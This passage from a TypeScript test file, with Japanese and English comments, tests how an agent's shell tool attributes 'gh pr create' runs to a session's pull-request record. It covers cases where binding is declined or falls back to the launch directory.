        expect(mockShellExecutionService.mock.calls.length).toBeGreaterThan(
          callsBefore,
        ),
      );
      promote?.(setPromoteAc!.mock.calls[0][0] as AbortController);
      resolveExecutionPromise({
        output,
        exitCode,
        aborted: false,
        ...result,
      } as ShellExecutionResult);
      const toolResult = await resultPromise;
      //
      // 日本語
      // 紐付けフックは投げっぱなし（fire-and-forget）なので、非同期の gh 帰属判定に少し時間を与える。
      // そうしないと「紐付けされなかった」という否定的なアサーションが、単にフックがまだ動いていないだけで通ってしまう。
      // The binding hook is fire-and-forget; give its async gh attribution a
      // beat so negative assertions cannot pass merely because the hook has
      // not scheduled yet.
      await new Promise((resolve) => setTimeout(resolve, 20));
      return toolResult;
    }

    // 【補足】テストで繰り返し使う PR URL 出力と、「作成、失敗したら既存 PR を表示」という複合コマンド。
    const PR_77 = 'https://github.com/o/r/pull/77\n';
    const PR_42 = 'https://github.com/o/r/pull/42\n';
    const CREATE_OR_VIEW =
      'gh pr create --fill || gh pr view --json url --jq .url';

    // 【補足】正常系: gh が新規 PR を解決できれば sidecar に source: 'create' で書き込み、セッションサービスへ通知することを確認。
    it('writes the PR sidecar when gh attributes the create to the branch PR', async () => {
      // 日本語: 本当の作成ケース。実行前スナップショットは `none`、実行後に gh が新しい PR を解決する。
      // A real create: pre-run snapshot `none`, gh resolves the new PR after.
      mockCreatedPr(77);
      await runShell(
        'gh pr create --title x --body y',
        'noise\nhttps://github.com/o/r/pull/77\n',
      );

      expect(upsertSessionPrsMock).toHaveBeenCalledWith(
        '/test/proj/chats/test-session.pr.json',
        [{ ...prRecord(77), source: 'create' }],
      );
      //
      // 日本語
      // デーモン（daemon）は子プロセスによる sidecar の書き込みを検知できない。
      // カタログへの通知があって初めて UI にバッジが表示される。
      // The daemon never sees the child's sidecar write; the catalog
      // notification is what makes the badge appear.
      expect(sessionServiceMock().emitSessionPrBound).toHaveBeenCalledWith(
        'test-session',
        prRecord(77),
      );
    });

    // 【補足】出力に複数の PR URL があっても、紐付けるのは gh がブランチから解決した PR であることを確認。
    it('binds the PR gh resolved even when a later echo prints another URL', async () => {
      //
      // 日本語
      // 置き換え（supersede）や変更履歴の echo が同じリポジトリの別 URL を出力しても、紐付けを左右してはならない。
      // ブランチに対する gh 自身の解決結果が優先される。
      // A supersede/changelog echo printing a second same-repo URL must not
      // steer the binding: gh's own resolution for the branch wins.
      mockCreatedPr(100);
      await runShell(
        'gh pr create --fill',
        'https://github.com/o/r/pull/100\nsuperseded by https://github.com/o/r/pull/42\n',
      );

      expectBound(100);
    });

    // 【補足】作成失敗（URL なし、exit 1）では紐付けないことを確認。
    it('does not bind when the create fails without a URL', async () => {
      fetchCurrentBranchPullRequestMock.mockResolvedValue({ status: 'none' });
      await runShell('gh pr create --title x', 'error: not logged in', 1);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    // 【補足】出力に URL があっても終了コードが非 0 なら紐付けないことを確認。
    it('does not bind a non-zero exit even when the output carries a URL', async () => {
      //
      // 日本語
      // 複合コマンドは、別のセグメントが PR URL を出力した後に非 0 で終わることがある。
      // 完全に成功した実行だけが紐付けできる。
      // A compound can exit non-zero after another segment printed a PR URL;
      // only a fully successful run may bind.
      fetchCurrentBranchPullRequestMock.mockResolvedValue(branchPr(1234));
      await runShell(
        'gh pr create --fill; cat notes.txt',
        'https://github.com/o/r/pull/1234\n',
        1,
      );

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    // 【補足】出力に URL があっても、gh がブランチの PR を解決できない（'none'）なら紐付けないことを確認。
    // echo やコメント内の文字列で偽の「gh pr create」を含むケースも含む。
    it('does not bind a URL that gh did not vouch for', async () => {
      //
      // 日本語
      // これらの形は実行条件のチェックを通過するが、gh はブランチの PR を解決しない。
      // 出力に同じリポジトリの URL があろうと、何も作成されていない。
      // These shapes pass the execution gate, but gh resolves no PR for the
      // branch: nothing was created, whatever same-repo URL the output has.
      fetchCurrentBranchPullRequestMock.mockResolvedValue({ status: 'none' });
      await runShell(
        'gh pr create --fill; cat notes.txt',
        'create failed\nhttps://github.com/o/r/pull/1234\n',
      );
      await runShell(
        'echo "retry: npm test && gh pr create --fill" && cat pr_url.txt',
        PR_42,
      );
      await runShell(
        'echo https://github.com/o/r/pull/42 # && gh pr create',
        PR_42,
      );

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    // 【補足】gh が新規 PR を解決しても、その URL がこの実行の出力にない場合は紐付けないことを確認（他所で作られた PR の誤紐付け防止）。
    it('does not bind when gh resolves a PR whose URL is absent from the output', async () => {
      //
      // 日本語
      // `--help` は実行条件のチェックを通過し、実行後に gh が新しい PR を解決するが、
      // この実行は作成した URL を出力していないので、出力チェックで紐付けを見送る。
      // `--help` passes the execution gate and gh resolves a new PR after the
      // run, but this run printed no created URL: the output check declines.
      mockCreatedPr(5);
      await runShell('gh pr create --help', 'usage: gh pr create\n');

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: URL absent from the command output',
      );
    });

    // 【補足】PR の判定は、ツールの作業ディレクトリ（target dir）ではなく、コマンドを実行したディレクトリで行うことを確認。
    it('attributes against the execution directory, not the target dir', async () => {
      //
      // 日本語
      // `directory` は別の登録済みワークスペースを指すことがある。代わりに target dir で判定すると
      // 何も紐付かないか、（たまたま出力に URL が出た）別リポジトリの PR を紐付けてしまう。
      // `directory` may point at another registered workspace; attributing the
      // target dir instead would bind nothing (or a wrong-repo PR whose URL
      // happens to appear in the output).
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77, 0, {
        directory: '/test/dir/nested',
      });

      expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
        '/test/dir/nested',
        undefined,
      );
      expectBound(77);
    });

    // 【補足】コマンド先頭の環境変数（GH_TOKEN=...）を、検証用の gh 呼び出しにも引き継ぐことを確認。
    it('passes inline gh credentials from the command to the verification legs', async () => {
      //
      // 日本語
      // 検証用の 2 つの gh 呼び出しは、確認済みの create と同じ認証で動く必要がある。そうでないと、
      // 環境に gh の認証がない状態での create を黙って見逃す。このレコードは process.env に「上書き重ね」する
      // （子プロセスの環境変数全体になるので、レコード単体だと PATH/HOME が消える）。
      // リポジトリ識別の呼び出しにもトークンが必要。
      // Both gh legs must authenticate as the gated create did, or a create
      // with no ambient gh auth silently misses. The record OVERLAYS
      // process.env (it becomes the child's whole env, so a bare record drops
      // PATH/HOME), and the repo-identity leg needs the token too.
      mockCreatedPr(77);
      await runShell('GH_TOKEN=t0ken gh pr create --fill', PR_77);

      // 【補足】`{ ...a, K: v }` はスプレッド構文によるオブジェクトのコピー＋上書き。
      const overlayEnv = { ...process.env, GH_TOKEN: 't0ken' };
      expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
        '/test/dir',
        overlayEnv,
      );
      expect(fetchAttributionRepoKeysMock).toHaveBeenCalledWith(
        '/test/dir',
        overlayEnv,
      );
    });

    // 【補足】gh が解決した PR が merged/closed なら（今回作られたものではないので）紐付けないことを確認。
    it('does not bind when gh resolves a merged or closed PR', async () => {
      //
      // 日本語
      // 再試行の形（作成失敗時に view する）は何も作らずに exit 0 で終わり、gh はブランチの「既存の」merged PR を解決する。
      // ここで紐付けると、その PR に 'open' を上書きし、新しい createdAt で一覧の末尾に移動させてしまう。
      // The retry shape exits 0 without creating anything and gh resolves the
      // branch's EXISTING merged PR; binding would stamp 'open' over it and
      // move the entry to the tail with a fresh createdAt.
      fetchCurrentBranchPullRequestMock.mockResolvedValue(
        branchPr(42, 'merged'),
      );
      await runShell(CREATE_OR_VIEW, PR_42);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      // 日本語: merged の PR も `status: 'pr'` として返る。それを示すのは state の値。
      // A merged PR arrives as `status: 'pr'`; the state is what names it.
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: post-run gh resolution',
        { status: 'pr', state: 'merged' },
      );
    });

    // 【補足】実行前から存在していた open PR は、今回作られたものではないので紐付けないことを確認。
    it('does not bind an open PR the branch already had before the run', async () => {
      //
      // 日本語
      // 実行前スナップショットと一致することは、何も作成されていない証拠。セッションを作成者として記録すると
      // バッジの紐付け時刻の順序が狂い、件数上限に達している場合はこの 1 件が正当な紐付けを追い出してしまう。
      // The matching pre-run snapshot proves nothing was created; stamping the
      // session as creator would falsify the badge's binding-time order, and
      // at the cap the single candidate would evict a genuine binding.
      fetchCurrentBranchPullRequestMock.mockReset();
      fetchCurrentBranchPullRequestMock.mockResolvedValue(branchPr(42));
      await runShell(CREATE_OR_VIEW, PR_42);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: PR already existed before the run',
        { number: 42 },
      );
    });

    // 【補足】実行前スナップショットの取得がエラーなら、判断材料がないので紐付けないことを確認（安全側に倒す）。
    it('does not bind when the pre-run snapshot errored', async () => {
      //
      // 日本語
      // エラーになった事前取得は何も証明しない。「失敗時は通す（fail open）」にすると、実行後の取得が回復したときに
      // 既存の PR を紐付けてしまう。2 つ目のモックを Once にしないのは、紐付けを見送ると 2 回目の取得が行われず、
      // Once の値が使われずに残って後のテストへ漏れるため。
      // An errored pre-run fetch proves nothing; failing open would bind the
      // existing PR once the post-run fetch recovers. The fallback is not Once:
      // declining skips the second fetch, so a Once would leak into later tests.
      fetchCurrentBranchPullRequestMock.mockResolvedValueOnce({
        status: 'error',
      });
      fetchCurrentBranchPullRequestMock.mockResolvedValue(branchPr(42));
      await runShell(CREATE_OR_VIEW, PR_42);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: pre-run PR snapshot unavailable',
      );
    });

    // 【補足】ログには実行後の解決ステータス（'none' か 'error'）をそのまま出し、原因を推測で言い換えないことを確認。
    it('names the post-run resolution status instead of paraphrasing a cause', async () => {
      //
      // 日本語
      // `none`（gh がブランチに PR がないと証明した）と `error`（gh がそもそも答えられなかった）は別の事実であり、
      // 後者が起きたときに前者としてログに出してはならない。
      // `none` (gh proved the branch has no PR) and `error` (gh could not
      // answer at all) are different facts; the log must not report the first
      // when the second happened.
      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ status: 'error' });
      await runShell(CREATE_OR_VIEW, PR_42);
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: post-run gh resolution',
        { status: 'error' },
      );

      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ status: 'none' });
      await runShell(CREATE_OR_VIEW, PR_42);
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: post-run gh resolution',
        { status: 'none' },
      );
    });

    // 【補足】`cd` で git リポジトリ外へ移動し GH_REPO で対象を指定した場合、2 つの gh 呼び出しを起動ディレクトリに向け直すことを確認。
    it('re-points both legs at the launch directory when the create targeted it from a non-repo directory', async () => {
      //
      // 日本語
      // `cd <scratch-nonrepo> && GH_REPO=o/r gh pr create …` の場合、推定ディレクトリには git リポジトリがないので
      // スナップショットは `error` となり、両方の呼び出しは起動ディレクトリ（親コミットの挙動と同じ）にフォールバックする。
      // スタブの順序は呼び出し順そのもの: スクラッチの事前取得 → 向け直し後の起動ディレクトリでの事前取得 → 起動ディレクトリでの事後取得。
      // `cd <scratch-nonrepo> && GH_REPO=o/r gh pr create …`: the derived
      // directory has no git repository, so its snapshot is `error` and both
      // legs fall back to the launch directory — what the parent commit did.
      // The stub order is the call order: scratch pre-run, launch pre-run
      // after re-pointing, launch post-run.
      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'error' })
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ ...branchPr(77), headRefName: 'main' });

      await runShell(
        'cd /scratch/norepo && GH_REPO=o/r gh pr create --title t --body b',
        PR_77,
      );

      expectBound(77);
      expect(fetchCurrentBranchNameMock).toHaveBeenCalledWith('/test/dir');
      //
      // 日本語
      // GH_REPO はコマンド先頭の環境変数（inline env）なので、検証用の呼び出しには `undefined` ではなく
      // 環境変数の上書き重ね（overlay）が渡る。ここでは起動ディレクトリでの呼び出しを検証する。
      // GH_REPO is inline env, so the verification legs receive an env
      // overlay rather than `undefined`; assert the launch-directory call.
      expect(fetchAttributionRepoKeysMock).toHaveBeenCalledWith(
        '/test/dir',
        expect.any(Object),
      );
    });

    // 【補足】本物の git リポジトリ内で gh がエラーになっただけの場合は、起動ディレクトリへ向け直さないことを確認。
    it('does not re-point a gh error in a real repo', async () => {
      //
      // 日本語
      // 起動ディレクトリへのフォールバックを正当化するのは「リポジトリが存在しない」場合だけ。
      // このファイルは fs を自動モックしているので、findGitRoot が実際に使う基本関数（existsSync）を通じて
      // git リポジトリであることを示す。実チェックアウト内での gh の一時的な失敗（flake）は、
      // エラーになったスナップショットの関門に引っかかるべきで、起動ブランチの既存 PR を紐付けてはならない。
      // findGitRoot は結合（join）の前にパスを解決（resolve）するので、Windows ではキーにドライブ文字が
      // 必要になる。ドライブなしの path.join ではなく path.resolve を使う。
      // Only a missing repository justifies the launch fallback. This file
      // auto-mocks fs, so prove git identity through the primitive findGitRoot
      // actually consumes. A gh flake in a real checkout must still hit the
      // errored-snapshot gate, not bind an existing launch-branch PR.
      // findGitRoot resolves before it joins, so the key must be drive-qualified
      // on Windows — path.resolve, not a drive-less path.join.
      vi.mocked(fs.existsSync).mockImplementation(
        (candidate) => candidate === path.resolve('/test/dir', '.git'),
      );
      fetchCurrentBranchPullRequestMock.mockResolvedValueOnce({
        status: 'error',
      });
      await runShell('cd nested && gh pr create --fill', PR_77);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledTimes(1);
    });

    // 【補足】`--repo` で別リポジトリを指定した場合、`cd` 先ではなく起動ディレクトリで判定し直すことを確認。
    it('re-points on an explicit --repo flag naming a different repository', async () => {
      //
      // 日本語
      // `cd <別のチェックアウト> && gh pr create --repo o/r` の場合、別チェックアウトは「異なる」リポジトリキーに
      // 解決されるので、フラグがそのリポジトリを指しているはずがない。そこで判定すると（そのブランチに PR がなく）
      // 紐付けを見送るが、親コミットでは起動リポジトリの PR を紐付けていた。同じリポジトリを指すフラグなら、
      // リゾルバは worktree を維持する（タイトルを引用符で囲むケースのテストで固定している）。
      // リゾルバはヘルパーに path.resolve(launchDir, target) を渡すので、スタブのキーも同じ方法で作る。
      // POSIX 形式の文字列リテラルでは、Windows ワークスペースのレーン（CI）でドライブ付きパスと一致しない。
      // `cd <another-checkout> && gh pr create --repo o/r`: the other checkout
      // resolves to a DIFFERENT repo key, so the flag cannot mean that repo.
      // Attributing there would decline (no PR for its branch), while the
      // parent commit bound the launch repo's PR. With a same-repo flag the
      // resolver would instead keep the worktree (pinned by the quoted-title
      // case).
      // The resolver hands the helper path.resolve(launchDir, target), so the
      // stub key must be derived the same way — a POSIX literal would not match
      // the drive-qualified path on the Windows workspace lane.
      const otherCheckout = path.resolve('/other/checkout');
      fetchAttributionRepoKeysMock.mockImplementation((dir) =>
        dir === otherCheckout
          ? Promise.resolve({ resolved: 'github.com/other/checkout' })
          : Promise.resolve({ resolved: 'github.com/o/r' }),
      );
      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ ...branchPr(77), headRefName: 'main' });

      await runShell(
        'cd /other/checkout && gh pr create --repo o/r --head main --title t --body b',
        PR_77,
      );

      expectBound(77);
    });

    // 【補足】it.each は同じテストを引数を変えて繰り返す（JUnit の @ParameterizedTest に相当）。%s に引数が入る。
    it.each(['-R o/r', '-R=o/r', '-Ro/r'])(
      're-points on the short repo flag %s naming a different repository',
      async (repoArg) => {
        //
        // 日本語
        // R3-1: gh の短縮形 -R フラグ（空白区切り・= 付き・直結のいずれも）が別リポジトリを指すときも、
        // --repo と同様に起動ディレクトリへの向け直しを起こさなければならない。
        // R3-1: gh's short -R flag (separated, equals, attached) must trigger
        // the same launch re-point as --repo when it names another repository.
        const otherCheckout = path.resolve('/other/checkout');
        fetchAttributionRepoKeysMock.mockImplementation((dir) =>
          dir === otherCheckout
            ? Promise.resolve({ resolved: 'github.com/other/checkout' })
            : Promise.resolve({ resolved: 'github.com/o/r' }),
        );
        fetchCurrentBranchPullRequestMock
          .mockResolvedValueOnce({ status: 'none' })
          .mockResolvedValueOnce({ status: 'none' })
          .mockResolvedValueOnce({ ...branchPr(77), headRefName: 'main' });

        await runShell(
          `cd /other/checkout && gh pr create ${repoArg} --head main --title t --body b`,
          PR_77,
        );

        expectBound(77);
      },
    );

    // 【補足】既に紐付け済みの PR なら、再通知（emitSessionPrBound）しないことを確認。
    it('does not re-emit when the resolved PR is already bound', async () => {
      //
      // 日本語
      // 実行前スナップショットが（gh の一時的失敗で）PR を見逃したため解決結果は永続化処理まで到達するが、
      // 書き込み処理が alreadyBound（紐付け済み）と報告するので、何も上書きされずカタログ通知も発火しない。
      // The pre-run snapshot missed the PR (a gh flake), so the resolution
      // reaches persistence; the write reports it alreadyBound, so nothing is
      // re-stamped and no catalog notification fires.
      mockCreatedPr(42);
      upsertSessionPrsMock.mockResolvedValue({
        prs: [],
        added: [],
        alreadyBound: [42],
        unresolved: [],
      });
      await runShell(CREATE_OR_VIEW, PR_42);

      expect(upsertSessionPrsMock).toHaveBeenCalledWith(
        '/test/proj/chats/test-session.pr.json',
        [{ ...prRecord(42), source: 'create' }],
      );
      expect(sessionServiceMock().emitSessionPrBound).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: already bound',
        { number: 42 },
      );
    });

    // 【補足】コマンド完了後に昇格（promote）要求が来て拒否された場合は、通常どおり紐付けることを確認。
    it('binds when a promote is refused after the command settled', async () => {
      //
      // 日本語
      // 昇格の中断は kind 'background' で発火するが、子プロセスは既に exit 0 と全出力で完了しているので、
      // 紐付けの関門はそのまま実行される。
      // The promote abort fires with kind 'background', but the child already
      // completed with exit 0 and full output, so the binding gate still runs.
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77, 0, {
        result: { aborted: true },
        promote: (promoteAc) => promoteAc.abort({ kind: 'background' }),
      });

      expectBound(77);
    });

    // 【補足】実行ディレクトリが特定できない（不透明な）create では、LLM 向けに「紐付けを起動ディレクトリで行った」旨の
    // 通知（SHELL_PR_BINDING_DIRECTORY_NOTICE）を出す。昇格拒否後でも通知が出ることを確認。
    it('emits the fallback notice when an opaque create is promote-refused', async () => {
      //
      // 日本語
      // 通知を出す条件は紐付けの関門 `(!aborted || wasPromoteRefused) && exitCode === 0` と同じ。
      // 昇格拒否の後に完了した不透明な create にも通知しなければならない。そうしないと、条件を
      // `!aborted && exitCode === 0` に単純化する変更で、この通知が黙って消えてしまう。
      // The notice condition mirrors the binding gate `(!aborted ||
      // wasPromoteRefused) && exitCode === 0`. An opaque create that settles
      // after a refused promote must still be told, or a simplification to
      // `!aborted && exitCode === 0` would silently drop it.
      mockCreatedPr(77);
      const result = await runShell(
        'cd $WORKTREE && gh pr create --fill',
        PR_77,
        0,
        {
          result: { aborted: true },
          promote: (promoteAc) => promoteAc.abort({ kind: 'background' }),
        },
      );

      expect(result.llmContent).toContain(SHELL_PR_BINDING_DIRECTORY_NOTICE);
    });

    // 【補足】ディレクトリが特定できる create では、昇格拒否されても通知を出さないことを確認。
    it('emits no fallback notice for a promote-refused NON-opaque create', async () => {
      //
      // 日本語
      // この条件分岐は、create が実際にフォールバックしたときにだけ意味を持つ。ディレクトリが証明できるなら、
      // 昇格拒否された実行も通常どおり紐付き、何も言うべきではない。無条件に発火するガードだと正常系で誤警告になる。
      // The disjunct exists only when the create actually fell back. With a
      // provable directory, promote-refused runs bind normally and nothing
      // should be said — a guard that fires unconditionally would spuriously
      // warn on the happy path.
      mockCreatedPr(77);
      const result = await runShell('gh pr create --fill', PR_77, 0, {
        result: { aborted: true },
        promote: (promoteAc) => promoteAc.abort({ kind: 'background' }),
      });

      expect(result.llmContent).not.toContain(
        SHELL_PR_BINDING_DIRECTORY_NOTICE,
      );
      expectBound(77);
    });

    // 【補足】キャンセル（exit 130）された create では通知を出さないことを確認。
    it('emits no fallback notice for a cancelled create', async () => {
      //
      // 日本語
      // キャンセルされた実行は紐付けの関門に到達していないので、「紐付けがフォールバックした」と伝えてはならない。
      // 昇格拒否のケースと対にして、2 つの条件の両方が正しく働くことを保つ。
      // A cancelled run never reached the binding gate, so it must not be
      // told that binding fell back. Pairs with the promote-refused case to
      // keep the two disjuncts honest.
      const result = await runShell(
        'cd $WORKTREE && gh pr create --fill',
        PR_77,
        0,
        {
          result: { aborted: true, exitCode: 130 },
        },
      );

      expect(result.llmContent).not.toContain(
        SHELL_PR_BINDING_DIRECTORY_NOTICE,
      );
    });

    // 【補足】実行中に昇格が成功した場合は、仕様上紐付けしないことを確認（意図的な制限の固定）。
    it('does not bind when a promote succeeds mid-run (documented scope)', async () => {
      //
      // 日本語
      // 昇格した create はレジストリ経由で完了する（出力はファイルへ流れる）ので、フォアグラウンドの関門は
      // それを見ない。設計上の対象外（bindGhPrCreate を参照）。実行前スナップショットだけが消費される。
      // A promoted create settles through the registry (output streams to a
      // file), so the foreground gate never sees it; out of scope by design
      // (see bindGhPrCreate). Only the pre-run snapshot is consumed.
      fetchCurrentBranchPullRequestMock.mockResolvedValueOnce({
        status: 'none',
      });
      const result = await runShell('gh pr create --fill', PR_77, 0, {
        result: { promoted: true, pid: 99999 },
        promote: () => {},
      });

      expect(result.llmContent).toContain('promoted to background');
      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    // 【補足】is_background で起動した create も紐付けの対象外であることを確認。
    it('does not bind an is_background create (documented scope)', async () => {
      //
      // 日本語
      // バックグラウンド実行では実行前スナップショットを取らず、その完了処理も関門に到達しない。
      // この制限を変えるときは意図的に変えるよう、テストで固定している。
      // No pre-run snapshot is taken for a background run and its settle never
      // reaches the gate: pinned so changing this limitation is deliberate.
      const result = await build('gh pr create --fill', {
        directory: '/test/dir',
        is_background: true,
      }).execute(new AbortController().signal);
      resolveExecutionPromise({
        output: PR_77,
        exitCode: 0,
        aborted: false,
      } as ShellExecutionResult);
      await new Promise((resolve) => setTimeout(resolve, 20));

      expect(result.llmContent).toContain('bg_');
      expectNotCalled(fetchCurrentBranchPullRequestMock, upsertSessionPrsMock);
    });

    // 【補足】コマンド内でブランチを切り替えた場合、実行後に解決された PR のブランチが実行前と違うので紐付けないことを確認。
    it('does not bind when the command switched branches mid-run', async () => {
      //
      // 日本語
      // 別ブランチをチェックアウトする複合コマンドは、実行後にそのブランチの既存 PR を解決する。
      // その head は実行前のブランチと異なる。
      // A compound that checks out another branch resolves that branch's
      // existing PR post-run; its head differs from the pre-run branch.
      mockCreatedPr(9, { headRefName: 'other-branch' });
      await runShell(
        'git checkout other-branch && gh pr create --fill || gh pr view --json url --jq .url',
        'https://github.com/o/r/pull/9\n',
      );

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: branch mismatch',
        { created: 'other-branch', expected: 'main' },
      );
    });

    // 【補足】実行前のブランチ名が取得できない場合は紐付けないことを確認。
    it('does not bind when the pre-run branch could not be captured', async () => {
      //
      // 日本語
      // detached HEAD や git の失敗では実行前のブランチが証明できない。実行後の取得で何が解決されても
      // それを紐付けず、見送る。
      // Detached HEAD or a git failure leaves the pre-run branch unproven;
      // decline instead of binding whatever the post-run fetch resolves.
      fetchCurrentBranchNameMock.mockResolvedValueOnce(undefined);
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    // 【補足】実行前のリポジトリ識別と異なるリポジトリの PR は紐付けないことを確認（攻撃・誤紐付けの防止）。
    it('does not bind a PR outside the pre-run repo identity', async () => {
      //
      // 日本語
      // コマンド内の `git remote set-url origin` や `gh repo set-default` は、実行後の解決先を別リポジトリに変える。
      // そのリポジトリの同名ブランチに open な PR があっても、実行前のリポジトリキーで弾く。
      // An in-command `git remote set-url origin` / `gh repo set-default`
      // retargets the post-run resolution at another repo whose same-named
      // branch holds an open PR; the pre-run repo keys decline it.
      fetchAttributionRepoKeysMock.mockResolvedValueOnce({
        resolved: 'github.com/o/r',
      });
      mockCreatedPr(5, { url: 'https://github.com/victim/other/pull/5' });
      await runShell(
        CREATE_OR_VIEW,
        'https://github.com/victim/other/pull/5\n',
      );

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    // 【補足】実行前のリポジトリ識別が解決できなければ紐付けないことを確認。
    it('does not bind when the pre-run repo identity could not be resolved', async () => {
      //
      // 日本語
      // gh がこのチェックアウトの帰属先リポジトリを答えられない場合は、スナップショットのエラー時と同様に
      // どこにも紐付けず見送る。
      // gh cannot say which repo this checkout attributes to: decline like
      // the errored-snapshot arm instead of binding anywhere.
      fetchAttributionRepoKeysMock.mockResolvedValueOnce({});
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    // 【補足】フォーク（fork）から親リポジトリへ PR を作るケースでは、親リポジトリの PR として紐付けることを確認。
    it('binds a fork-layout create attributed to the parent repo', async () => {
      //
      // 日本語
      // フォークのチェックアウトからは、gh は PR 操作を「親」リポジトリに解決する。そのため
      // フォーク元（parent）の識別も実行前の集合に含める。
      // From a fork checkout gh resolves PR operations to the PARENT repo, so
      // the fork-parent identity is part of the pre-run set.
      fetchAttributionRepoKeysMock.mockResolvedValueOnce({
        resolved: 'github.com/fork/r',
        parent: 'github.com/o/r',
      });
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77);

      expectBound(77);
    });

    // 【補足】実行中にセッションがアーカイブされた場合、アーカイブ側の sidecar パスに書き込むことを確認。
    it('writes the binding to the archived sidecar when the session was archived mid-run', async () => {
      //
      // 日本語
      // gh とのやり取りの最中にアーカイブ状態へ移っても、紐付けを（復活した）アクティブ側の sidecar に
      // 置き去りにしてはならない。保存場所はロック付きの書き込み直前に解決し直す。
      // An archive transition during the gh round-trip must not strand the
      // binding on a resurrected active sidecar: the location is re-resolved
      // immediately before the locked mutation.
      mockCreatedPr(77);
      const sessionService = sessionServiceMock();
      sessionService.getSessionLocation = vi.fn().mockResolvedValue('archived');
      sessionService.getPrSessionPathForArchiveState.mockImplementation(
        (_sessionId: string, state: string) =>
          `/test/proj/chats-${state}/test-session.pr.json`,
      );
      await runShell('gh pr create --fill', PR_77);

      expect(upsertSessionPrsMock).toHaveBeenCalledWith(
        '/test/proj/chats-archived/test-session.pr.json',
        [expect.objectContaining({ number: 77 })],
      );
    });

    //
    // 日本語
    // 帰属判定の 2 つの gh 呼び出しは、create が実際に動くディレクトリについて gh に問い合わせなければならない。
    // そうしないと、モデルが `directory` パラメータを使わずに書いた `cd <worktree> && gh pr create` では
    // 起動ブランチ（PR がない）のスナップショットを取ってしまい、黙って紐付けを見送る
    // （実際の障害事例: セッション d0911852 / 195215bf）。
    // 【補足】この describe では、コマンド文字列をシェル構文として解析し、gh pr create が実行される
    // ディレクトリ（cd の行き先）を推定できるか、推定できない（不透明な）場合に起動ディレクトリへ
    // フォールバックして LLM に通知するか、を多数のコマンド形で検証する。
    // Both attribution legs must ask gh about the directory the create runs
    // in. A model-authored `cd <worktree> && gh pr create` without the
    // `directory` param otherwise snapshots the launch branch — which has no
    // PR — and declines silently (live incidents: sessions d0911852 / 195215bf).
    describe('attribution directory resolution', () => {
      /**
       * The resolver joins with the platform-native `path.resolve`, so an
       * expectation for a RESOLVED directory must be derived the same way —
       * a POSIX literal would not match on the Windows workspace lane, and
       * mocking `os.platform()` does not change Node's `path` implementation.
       * Expectations for the LAUNCH directory stay literal: that value is
       * passed through untouched, never resolved.
       *
       * 日本語
       * リゾルバはプラットフォーム依存の `path.resolve` で結合するので、「解決後」のディレクトリの期待値も
       * 同じ方法で作る必要がある。POSIX 形式のリテラルは Windows ワークスペースのレーンで一致せず、
       * `os.platform()` をモックしても Node の `path` 実装は変わらない。
       * 「起動」ディレクトリの期待値はリテラルのままでよい: その値は解決されずにそのまま渡されるため。
       */
      const resolved = (...segments: string[]) => path.resolve(...segments);

      /** Asserts both gh legs ran in `dir` and the create bound. （2 つの gh 呼び出しが `dir` で実行され、create が紐付いたことを検証する。） */
      const expectAttributedIn = async (dir: string) => {
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          dir,
          undefined,
        );
        expect(fetchCurrentBranchNameMock).toHaveBeenCalledWith(dir);
        expect(fetchAttributionRepoKeysMock).toHaveBeenCalledWith(
          dir,
          undefined,
        );
        expectBound(77);
      };

      /** Asserts fallback to the launch directory plus the model notice. （起動ディレクトリへのフォールバックと、モデル向け通知を検証する。） */
      const expectOpaqueFallback = (result: ToolResult) => {
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          '/test/dir',
          undefined,
        );
        expect(result.llmContent).toContain(SHELL_PR_BINDING_DIRECTORY_NOTICE);
        expect(result.returnDisplay).toMatchObject({
          notices: expect.arrayContaining([SHELL_PR_BINDING_DIRECTORY_NOTICE]),
        });
      };

      // 【補足】ここから: ディレクトリが推定できる（解決可能な）コマンド形のテスト群。
      it('attributes a single literal cd in the directory it names', async () => {
        mockCreatedPr(77);
        await runShell('cd /test/dir/nested && gh pr create --fill', PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

